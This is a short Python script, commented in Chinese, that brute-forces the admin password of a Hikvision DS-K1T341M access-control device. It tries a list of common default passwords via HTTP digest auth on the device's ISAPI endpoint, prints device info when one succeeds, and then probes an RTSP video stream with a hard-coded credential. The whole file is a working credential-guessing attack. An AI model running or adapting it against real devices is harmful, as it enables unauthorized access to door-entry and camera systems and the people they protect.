"""DS-K1T341M 密码爆破 + API 测试"""
import requests
from requests.auth import HTTPDigestAuth

ip = '192.168.1.110'

# 门禁设备常见密码
passwords = [
    'asdASD321',      # 摄像头密码
    'admin123',        # 常见
    'Admin123',        # 常见
    'admin12345',
    'hik12345',
    '12345678',
    '888888',
    'password',
    'Hik12345',
    'hikvision',
    'Abc12345',
    # 激活密码常见格式
    'abc12345',
    'ABCD1234',
    '123456789',
    '',                # 空密码
]

print('=== 密码尝试 ===')
for pwd in passwords:
    try:
        r = requests.get(f'http://{ip}/ISAPI/System/deviceInfo',
                        auth=HTTPDigestAuth('admin', pwd), timeout=3)
        if r.status_code == 200:
            print(f'  ✅ admin:{pwd} => HTTP 200!')
            print(f'  {r.text[:500]}')
            break
        elif r.status_code != 401:
            print(f'  admin:{pwd} => HTTP {r.status_code}')
    except Exception as e:
        print(f'  admin:{pwd} => Error: {str(e)[:50]}')

# 如果以上都不行，尝试从 NVR/平台获取
print('\n=== 尝试通过 RTSP 验证设备型号 ===')
try:
    import cv2
    # RTSP 子码流
    rtsp_url = f'rtsp://admin:asdASD321@{ip}:554/Streaming/Channels/102'
    cap = cv2.VideoCapture(rtsp_url, cv2.CAP_FFMPEG)
    if cap.isOpened():
        w = cap.get(cv2.CAP_PROP_FRAME_WIDTH)
        h = cap.get(cv2.CAP_PROP_FRAME_HEIGHT)
        print(f'  RTSP 连接成功! 分辨率: {w}x{h}')
        cap.release()
    else:
        print('  RTSP 连接失败 (可能需要不同密码)')
except Exception as e:
    print(f'  RTSP: {str(e)[:80]}')

print('\nDone.')
